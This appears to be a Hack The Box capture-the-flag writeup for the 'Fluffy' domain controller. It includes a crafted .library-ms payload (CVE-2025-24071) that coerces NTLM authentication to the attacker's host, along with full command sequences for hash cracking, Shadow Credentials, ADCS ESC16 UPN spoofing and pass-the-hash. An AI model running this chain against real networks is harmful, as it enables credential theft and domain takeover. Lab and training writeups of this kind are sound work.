# Fluffy — Hack The Box Writeup

| Property       | Value                                                                   |
|----------------|-------------------------------------------------------------------------|
| **Machine**    | Fluffy                                                                  |
| **OS**         | Windows Server (Domain Controller)                                      |
| **IP**         | 10.129.108.140                                                          |
| **Domain**     | fluffy.htb                                                              |
| **Difficulty** | Easy                                                                    |
| **Author**     | PeterTheFlower/Pitiliti1                                                               |
| **Tags**       | Active Directory, BloodHound, Guest SMB, RID Brute, NTLM Coercion, CVE-2025-24071, NTLMv2 Cracking, ACL Abuse, Shadow Credentials, ADCS ESC16, GenericAll, ESC16, UPN Spoofing |

---

## Summary

Fluffy is an Easy Windows Domain Controller machine that demonstrates a complete Active Directory compromise chain. The attack begins by  using the provided low-privilege credentials to reach the writable `IT` share. A PDF found there advertises a set of CVEs to patch, and one of them — `CVE-2025-24071` — is still unpatched, allowing us to coerce an NTLM authentication from a privileged user via a malicious `.library-ms` file inside a ZIP archive. After cracking the captured NetNTLMv2 hash we pivot to `p.agila`, a member of `Service Account Managers` with `GenericAll` over the `Service Accounts` group. Adding ourselves to that group grants `GenericWrite` over several service accounts, enabling `Shadow Credentials` extraction of the `winrm_svc` NT hash for initial shell access. Finally, an ADCS `ESC16` misconfiguration on `ca_svc` lets us spoof the `administrator` UPN, request a certificate, and authenticate as Domain Admin.

---
Go to 1.6 ....
## 1. Reconnaissance

### 1.1 Port Scan

```bash
nmap -p- -Pn -v -sV -sC -T4 -oN nmap.txt 10.129.108.140
```

| Port      | State | Service      | Version / Notes                               |
|-----------|-------|--------------|-----------------------------------------------|
| 53/tcp    | open  | DNS          | Simple DNS Plus                               |
| 88/tcp    | open  | Kerberos     | Microsoft Windows Kerberos                    |
| 139/tcp   | open  | NetBIOS      | Microsoft Windows netbios-ssn                 |
| 389/tcp   | open  | LDAP         | AD LDAP — Domain: **fluffy.htb**              |
| 445/tcp   | open  | SMB          | Signing **enabled and required**              |
| 464/tcp   | open  | kpasswd5     | Kerberos password change                      |
| 593/tcp   | open  | RPC over HTTP| Microsoft Windows RPC over HTTP 1.0           |
| 636/tcp   | open  | LDAPS        | Microsoft Windows AD LDAP over SSL            |
| 3268/tcp  | open  | LDAP GC      | Global Catalog                                |
| 3269/tcp  | open  | LDAPS GC     | Global Catalog over SSL                       |
| 5985/tcp  | open  | WinRM        | Microsoft HTTPAPI 2.0                         |
| 9389/tcp  | open  | ADWS         | .NET Message Framing                          |

> **Key observations:**
> - Standard DC ports (53, 88, 389, 636, 3268, 3269) confirm this is a Domain Controller.
> - The LDAP certificate is issued by **fluffy-DC01-CA** — the domain has an ADCS Certificate Authority, which will be relevant later.
> - SMB signing is **required**, ruling out NTLM relay attacks.
> - **WinRM (5985)** is available for shell access with valid credentials.

### 1.2 DNS Enumeration

We first try a reverse lookup and a zone transfer, neither of which yields results:

```bash
dig @10.129.108.140 -x 10.129.108.140
# status: SERVFAIL


#from smb enum we know that the domain name is fluffy.htb
dig axfr @10.129.108.140 fluffy.htb
# ; Transfer failed.
```

A direct `ANY` query on the domain reveals the DC hostname:

```bash
dig @10.129.108.140 fluffy.htb any
# fluffy.htb.   600   IN  A     10.129.232.82
# fluffy.htb.   3600  IN  NS    dc01.fluffy.htb.
# dc01.fluffy.htb. 3600 IN A    10.129.108.140
```

> **Why check DNS first?**
> SMB already told us the domain is `fluffy.htb`, but resolving `dc01.fluffy.htb` and adding it to `/etc/hosts` ensures Kerberos and WinRM connect to the correct hostname.

### 1.3 SMB Enumeration 

```bash
nxc smb 10.129.108.140
# [*] Windows 10 / Server 2019 Build 17763 (name:DC01) (domain:fluffy.htb) (signing:True) (SMBv1:False) (Null Auth:True) (DC:True)
```

Anonymous and null sessions are denied, but the **Guest** account is accepted and exposes a share listing:

```bash
nxc smb 10.129.108.140 -u 'Guest' -p '' --shares
# Share           Permissions            Remark
# -----           -----------            ------
# ADMIN$                                 Remote Admin
# C$                                     Default share
# IPC$            READ                   Remote IPC
# IT
# NETLOGON                               Logon server share
# SYSVOL                                 Logon server share
```

> **Key observation:**
> The `IT` share has no listed permissions for Guest yet, but its presence hints at a repository used by the IT department. We will revisit it once we have real credentials.

### 1.4 RID Brute — User Enumeration

`enumdomusers` over `rpcclient` is denied, so we fall back to RID cycling through the Guest session:

```bash
nxc smb 10.129.108.140 -u 'Guest' -p '' --rid-brute
```

```bash
cat rid-brute.txt | grep -i user | awk {'print $6'} | grep -v '\$$' | cut -d '\' -f 2 > usernames.txt
```

Notable accounts discovered:

| RID  | Account        | Type      |
|------|----------------|-----------|
| 500  | Administrator  | User      |
| 1103 | ca_svc         | User      |
| 1104 | ldap_svc       | User      |
| 1601 | p.agila        | User      |
| 1603 | winrm_svc      | User      |
| 1605 | j.coffey       | User      |
| 1606 | j.fleischman   | User      |

### 1.5 AS-REP Roasting Attempt

```bash
python3 /opt/impacket/examples/GetNPUsers.py fluffy.htb/ -dc-ip 10.129.108.140 -no-pass -usersfile usernames.txt
# [-] User Administrator doesn't have UF_DONT_REQUIRE_PREAUTH set
# [-] User ca_svc doesn't have UF_DONT_REQUIRE_PREAUTH set
# [-] User p.agila doesn't have UF_DONT_REQUIRE_PREAUTH set
# ...
```

No account has `UF_DONT_REQUIRE_PREAUTH`, so AS-REP Roasting is a dead end.

### 1.6 Initial Credentials - I forgot that we were given credentials at the begining XDDDDD

We start with provided credentials:

```
j.fleischman : J0elTHEM4n1990!
```

---

## 2. Domain Enumeration — BloodHound

### 2.1 Data Collection

```bash
bloodhound-python -u 'j.fleischman' -p 'J0elTHEM4n1990!' -ns 10.129.108.140 -d fluffy.htb -c all
```

### 2.2 Kerberoastable Users

BloodHound identifies three service accounts with registered SPNs:

![BloodHound — Kerberoastable users](images_writeup/kerberoastable_users.png)

```bash
python3 /opt/impacket/examples/GetUserSPNs.py 'fluffy.htb/j.fleischman:J0elTHEM4n1990!' -request -dc-ip 10.129.108.140
# ServicePrincipalName    Name       MemberOf
# ADCS/ca.fluffy.htb      ca_svc     CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
# LDAP/ldap.fluffy.htb    ldap_svc   CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
# WINRM/winrm.fluffy.htb  winrm_svc  CN=Service Accounts,CN=Users,DC=fluffy,DC=htb
```

We extract the three TGS hashes and attempt an offline crack:

```bash
hashcat -m 13100 kerbearoasting.hashes /usr/share/wordlists/rockyou.txt
```

> **Dead end — Kerberoasting:**
> None of the three TGS hashes cracked against `rockyou.txt`. This is intentional — the service account passwords are strong machine-generated secrets. The intended path bypasses Kerberoasting entirely and instead abuses an insecure file upload reached through the `IT` share.

---

## 3. Initial Access — NTLM Coercion via CVE-2025-24071

### 3.1 The IT Share

`j.fleischman` is not in any privileged group and has no outbound attack paths in BloodHound. Re-enumerating shares with his credentials reveals that the `IT` share is now **readable and writable**:

```bash
nxc smb 10.129.108.140 -u 'j.fleischman' -p 'J0elTHEM4n1990!' --shares
# Share           Permissions            Remark
# IT              READ,WRITE
```

```bash
smbclient -U 'fluffy.htb/j.fleischman%J0elTHEM4n1990!' //10.129.108.140/IT
smb: \> ls
#   Everything-1.4.1.1026.x64
#   Everything-1.4.1.1026.x64.zip
#   KeePass-2.58
#   KeePass-2.58.zip
#   Upgrade_Notice.pdf
smb: \> get Upgrade_Notice.pdf
```

The `KeePass-2.58` directory only contains the installer executable — there is no `.kdbx` database to crack here.

### 3.2 Analysis of Upgrade_Notice.pdf

The PDF lists several CVEs that are supposedly "to be patched". If any of them remain unpatched on this host, they become our entry point.

> **Theory — CVE-2025-24071:**
> This vulnerability abuses the handling of `.library-ms` files (Windows Library files — XML documents that describe a collection of filesystem or network locations). When a ZIP archive containing a crafted `.library-ms` file is extracted, Windows Explorer parses the file and — without any user interaction beyond extraction — resolves the embedded `simpleLocation` URL. By pointing that URL at an attacker-controlled SMB share (`\\ATTACKER_IP\share`), the victim's machine performs an outbound NTLM authentication, leaking a **NetNTLMv2** challenge/response that we can capture and crack offline.

### 3.3 Crafting the Malicious Library File

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
    <name>@shell32.dll,-34575</name>
    <ownerSID>S-1-5-21-379071477-2495173225-776587366-1000</ownerSID>
    <version>1</version>
    <isLibraryPinned>true</isLibraryPinned>
    <iconReference>imageres.dll,-1002</iconReference>
    <templateInfo>
        <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
    </templateInfo>
    <searchConnectorDescriptionList>
        <searchConnectorDescription publisher="Microsoft" product="Windows">
            <description>@shell32.dll,-34577</description>
            <isDefaultSaveLocation>true</isDefaultSaveLocation>
            <simpleLocation>
                <url>\\10.10.15.197\share</url> #here is what I changed
            </simpleLocation>
        </searchConnectorDescription>
        <searchConnectorDescription publisher="Microsoft" product="Windows">
            <description>@shell32.dll,-34579</description>
            <isDefaultNonOwnerSaveLocation>true</isDefaultNonOwnerSaveLocation>
            <simpleLocation>
                <url>knownfolder:{ED4824AF-DCE4-45A8-81E2-FC7965083634}</url>
                <serialized>MBAAAEAFCAAA...HJIfK9AAAAAA</serialized>
            </simpleLocation>
        </searchConnectorDescription>
    </searchConnectorDescriptionList>
</libraryDescription>
```

The `simpleLocation` URL points to our attacking host. We package the file into a ZIP and start Responder to catch the authentication:

```bash
zip documents.zip config.library-ms
sudo responder -I tun0
```

### 3.4 Upload and Coercion

 Upload the archive into the writable `IT` share, where the victim's automated IT tooling will extract it:

```bash
smbclient -U 'fluffy.htb/j.fleischman%J0elTHEM4n1990!' //10.129.108.140/IT
smb: \> put documents.zip
# putting file documents.zip as \documents.zip (7.1 kB/s) (average 7.1 kB/s)
```

Responder captures the NetNTLMv2 hash of **`p.agila`**:

```bash
[SMB] NTLMv2-SSP Client   : 10.129.108.140
[SMB] NTLMv2-SSP Username : FLUFFY\p.agila
[SMB] NTLMv2-SSP Hash     : p.agila::FLUFFY:f39339d12b338a1c:A67F0E67C15E1F9ED5B2C4A1FB63DBD5:01010000000000000098C077CD82DD01E5ACC3773F1C90EC...
```

> **Why this works:**
> The `IT` share is writable by j.fleischamn user and is watched by automated extraction tooling. The crafted `.library-ms` triggers an NTLM authentication to our share the moment the archive is unpacked — no phishing, no user opening a file directly.

### 3.5 Cracking the NetNTLMv2 Hash

```bash
hashcat -m 5600 p.agila.ntlmv2.hash /usr/share/wordlists/rockyou.txt
```

**Cracked password:** `prometheusx-303`

```bash
nxc smb 10.129.108.140 -u 'p.agila' -p 'prometheusx-303'
# [+] fluffy.htb\p.agila:prometheusx-303
```

Credentials confirmed.

---

## 4. Lateral Movement — ACL Abuse and Shadow Credentials

### 4.1 BloodHound — p.agila's Privileges

Checking shares as `p.agila` yields nothing new, so we return to BloodHound:

![BloodHound — p.agila GenericAll over Service Accounts](images_writeup/bloodhound_p_agila.png)

`p.agila` is a member of **Service Account Managers**, which holds **GenericAll** over the `Service Accounts` group. That group in turn has **GenericWrite** over the service accounts:

![BloodHound — Service Accounts GenericWrite over service accounts](images_writeup/bloodhound_service_accounts.png)

> **Theory — GenericAll + GenericWrite:**
> `GenericAll` over a group grants full control of the group object — including the ability to **add members**. Adding ourselves to `Service Accounts` inherits every permission the group holds. Since the group has `GenericWrite` over `ldap_svc`, `ca_svc` and `winrm_svc`, we can now write to their attributes, which is the exact primitive needed for **Shadow Credentials** (we add our public key to msDS-KeyCredentialLink attribute on another user. This makes us privileged to authenticate as the user granting his TGT and getting PAC structure, finally getting user's NT hash)

Our plan: join `Service Accounts`, then use Shadow Credentials to obtain `winrm_svc`'s NT hash.

### 4.2 Adding p.agila to Service Accounts

```bash
bloodyad -u 'p.agila' -p 'prometheusx-303' -d fluffy.htb -i 10.129.108.140 add groupmember 'Service Accounts' 'p.agila'
# [+] p.agila added to Service Accounts
```

### 4.3 Shadow Credentials — winrm_svc and ca_svc

> **Theory — Shadow Credentials:**
> Shadow Credentials abuse the `msDS-KeyCredentialLink` attribute, which stores public keys used for passwordless (certificate-based) authentication. With write access to that attribute, we can inject our own key, authenticate as the target using PKINIT, obtain a TGT, and retrieve the account's NT hash — without ever knowing or resetting its password.

```bash
certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account winrm_svc -dc-ip 10.129.108.140 -dc-host 10.129.108.140
# [*] Adding Key Credential ... to the Key Credentials for 'winrm_svc'
# [*] Got TGT
# [*] Saving credential cache to 'winrm_svc.ccache'
# [*] NT hash for 'winrm_svc': 33bd09dcd697600edf6b3a7af4875767
```

We repeat the same technique against `ca_svc`, which we will need for the privilege escalation stage:

```bash
certipy-ad shadow auto -u 'p.agila@fluffy.htb' -p 'prometheusx-303' -account ca_svc -dc-ip 10.129.108.140 -dc-host 10.129.108.140
# [*] Saving credential cache to 'ca_svc.ccache'
# [*] NT hash for 'ca_svc': ca0f4f9e9eb8a092addf53bb03fc98c8
```

### 4.4 WinRM Access and User Flag

```bash
evil-winrm -i 10.129.108.140 -u 'winrm_svc' -H '33bd09dcd697600edf6b3a7af4875767'
```

```powershell
*Evil-WinRM* PS C:\Users\winrm_svc\Desktop> type user.txt
cc06ff3eb4924b2476805d9c359f3e45
```

**🚩 User flag obtained.**

---

## 5. Privilege Escalation — ADCS ESC16 and UPN Spoofing

### 5.1 Enumerating ADCS

With `ca_svc`'s NT hash we enumerate the Certificate Authority for vulnerable configurations:

```bash
certipy-ad find -vulnerable -u 'ca_svc@fluffy.htb' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip 10.129.108.140 -stdout
```

```bash
   [!] Vulnerabilities
      ESC16                             : Security Extension is disabled.
    [*] Remarks
      ESC16                             : Other prerequisites may be required for this to be exploitable. See the wiki for more details.
Certificate Templates                   : [!] Could not find any certificate templates
```

> **Theory — ESC16 (Security Extension Disabled):**
> The certificate templates we normally abuse for privilege escalation (like the `User` template) enforce a **security extension** (`szOID_NTDS_CA_SECURITY_EXT`) that embeds the requester's true SID in the issued certificate. Certificate Authorities with the security extension **disabled** fail to bind the resulting certificate to an object SID. When combined with a template that lets us control the Subject Alternative Name (SAN / UPN), we can request a certificate claiming to be **any user — including the Domain Administrator — and authenticate as them.**

Here, no certificate templates are directly returned as vulnerable, but the CA itself reports `ESC16`. This means we can reach the privileged flow through the `User` template combined with UPN spoofing on an account under our control.

### 5.2 UPN Spoofing on ca_svc

Because we control `ca_svc` (via its NT hash) and the CA does not stamp a SID into the certificate, we first rewrite `ca_svc`'s UPN to impersonate `administrator`:

```bash
certipy-ad account -u 'winrm_svc@fluffy.htb' -hashes '33bd09dcd697600edf6b3a7af4875767' -dc-ip 10.129.108.140 -user 'ca_svc' -upn 'administrator' update
# [*] Updating user 'ca_svc':
#     userPrincipalName                   : administrator
# [*] Successfully updated 'ca_svc'
```

> **Why change the UPN?**
> The `User` template copies the account's `userPrincipalName` into the certificate's Subject Alternative Name. By setting the UPN to `administrator`, the CA issues a certificate whose SAN reads `administrator` while the SID is still `ca_svc`'s. Because ESC16 omitted the security extension, nothing in the certificate contradicts that spoofed identity.

### 5.3 Requesting the Certificate

```bash
certipy-ad req -u 'ca_svc@fluffy.htb' -hashes 'ca0f4f9e9eb8a092addf53bb03fc98c8' -dc-ip 10.129.108.140 -target 'DC01.fluffy.htb' -ca 'fluffy-DC01-CA' -template 'User'
# [*] Requesting certificate via RPC
# [*] Request ID is 26
# [*] Got certificate with UPN 'administrator'
# [*] Certificate has no object SID
# [*] Saving certificate and private key to 'administrator.pfx'
```

The `Got certificate with UPN 'administrator'` and `Certificate has no object SID` lines are the smoking gun for ESC16.

We restore `ca_svc`'s original UPN to keep the environment clean:

```bash
certipy-ad account -u 'winrm_svc@fluffy.htb' -hashes '33bd09dcd697600edf6b3a7af4875767' -dc-ip 10.129.108.140 -user 'ca_svc' -upn 'ca_svc@fluffy.htb' update
# [*] Successfully updated 'ca_svc'
```

### 5.4 Authenticating as Administrator

```bash
certipy-ad auth -pfx administrator.pfx -username 'administrator' -domain fluffy.htb -dc-ip 10.129.108.140
# [*] Certificate identities:
# [*]     SAN UPN: 'administrator'
# [*] Trying to get TGT...
# [*] Got TGT
# [*] Saving credential cache to 'administrator.ccache'
# [*] NT hash for 'administrator@fluffy.htb': aad3b435b51404eeaad3b435b51404ee:8da83a3fa618b6e3a00e93f676c92a6e
```

### 5.5 Pass-the-Hash — Domain Admin Access

> **Theory — Pass-the-Hash (PtH):**
> NTLM authentication uses the NT hash (MD4 of the password) as the authentication secret rather than the plaintext. Possessing the hash alone is sufficient to authenticate. `Evil-WinRM` supports the `-H` flag to pass a hash directly.

```bash
evil-winrm -i 10.129.108.140 -u 'administrator' -H '8da83a3fa618b6e3a00e93f676c92a6e'
```

```powershell
*Evil-WinRM* PS C:\Users\Administrator\Documents> type ..\Desktop\root.txt
602b1837371f9bfebf75eebcd2a787c8
```

**🚩 Root flag obtained.**

---

## 6. Attack Path Summary

```
  Guest (anonymous SMB)
       │
       │ RID brute → user list
       │ Provided creds: j.fleischman : J0elTHEM4n1990!
       ▼
  IT share (READ,WRITE)
       │
       │ Upgrade_Notice.pdf → CVE-2025-24071 unpatched
       │ Malicious .library-ms in ZIP → Responder
       │ NetNTLMv2 cracking → "prometheusx-303"
       ▼
  p.agila
       │
       │ Member of Service Account Managers
       │ GenericAll over Service Accounts group
       │ Join group → GenericWrite over service accounts
       │ Shadow Credentials → winrm_svc NT hash
       ▼
  winrm_svc
       │
       │ 🚩 user.txt
       │ Shadow Credentials → ca_svc NT hash
       │ ADCS ESC16 (no security extension)
       │ UPN spoof ca_svc → administrator
       │ Request User template cert → administrator.pfx
       ▼
  Administrator (Pass-the-Hash)
       │
       │ 🚩 root.txt
       ▼
  FULL DOMAIN COMPROMISE
```

---

## 7. Tools Used

| Tool             | Purpose                                             |
|------------------|------------------------------------------------------|
| Nmap             | Port scanning, service enumeration                   |
| dig              | DNS enumeration, zone transfer attempts              |
| NetExec (nxc)    | SMB enumeration, shares, RID brute                   |
| rpcclient        | RPC user enumeration attempts                        |
| GetNPUsers.py    | AS-REP Roasting attempt                              |
| BloodHound       | AD attack path visualization                         |
| bloodhound-python| BloodHound data collection from Linux                |
| GetUserSPNs.py   | Kerberoasting — TGS request                          |
| Hashcat          | NetNTLMv2 hash cracking (mode 5600)                  |
| Responder        | Capturing coerced NTLM authentication                |
| smbclient        | Reading/writing files on the IT share                |
| bloodyAD         | Adding p.agila to the Service Accounts group         |
| Certipy          | Shadow Credentials, ADCS enumeration, ESC16 abuse    |
| Evil-WinRM       | Remote shell via WinRM (Pass-the-Hash)               |

---

## 8. Lessons Learned

1. **Writable shares feed coercion attacks** — the `IT` share accepted uploads from any authenticated user and was automatically processed by IT tooling. Combined with an unpatched library-file parsing bug (`CVE-2025-24071`), this turned a harmless file drop into a NetNTLMv2 capture primitive that worked without any user opening a file.

2. **A PDF telling you what to patch is a gift** — the `Upgrade_Notice.pdf` effectively documented the very vulnerability that was still exploitable. In real engagements, patch advisories and change logs frequently point to the exact misconfigurations that have not yet been remediated.

3. **Group nesting amplifies ACL abuse** — `p.agila` was not directly powerful, but membership in `Service Account Managers` gave `GenericAll` over `Service Accounts`, which in turn had `GenericWrite` over every service account. Understanding nested delegation is the difference between a dead end and a full compromise.

4. **ESC16 removes the guardrail that makes certificate abuse safe** — when the CA omits the object SID from issued certificates, a valid, correctly-issued certificate can claim to be the Domain Administrator purely through UPN manipulation. Shadow Credentials got us the foothold; a single misconfigured CA template took us to Domain Admin.

5. **Shadow Credentials are stealthy and reversible** — unlike password resets, `certipy-ad shadow auto` restores the original `msDS-KeyCredentialLink` value after extracting the hash, leaving no dangling credential for defenders to find.

---

## References

- [BloodHound — AD Attack Path Visualization](https://bloodhound.readthedocs.io/)
- [bloodyAD — AD Privilege Escalation Tool](https://github.com/CravateRouge/bloodyAD)
- [Certipy — ADCS Attack Toolkit](https://github.com/ly4k/Certipy)
- [MITRE ATT&CK — Forced Authentication (T1187)](https://attack.mitre.org/techniques/T1187/)
- [MITRE ATT&CK — NTLM (T1557.001)](https://attack.mitre.org/techniques/T1557/001/)
- [MITRE ATT&CK — Account Manipulation (T1098)](https://attack.mitre.org/techniques/T1098/)
- [CVE-2025-24071 — NTLM Hash Disclosure via .library-ms](https://nvd.nist.gov/vuln/detail/CVE-2025-24071)
- [HackTricks — Shadow Credentials](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/shadow-credentials.html)
- [HackTricks — ADCS ESC16](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html)
- [The Hacker Recipes — NTLM Coercion](https://www.thehacker.recipes/ad/movement/mitm-and-coerced-authentications)
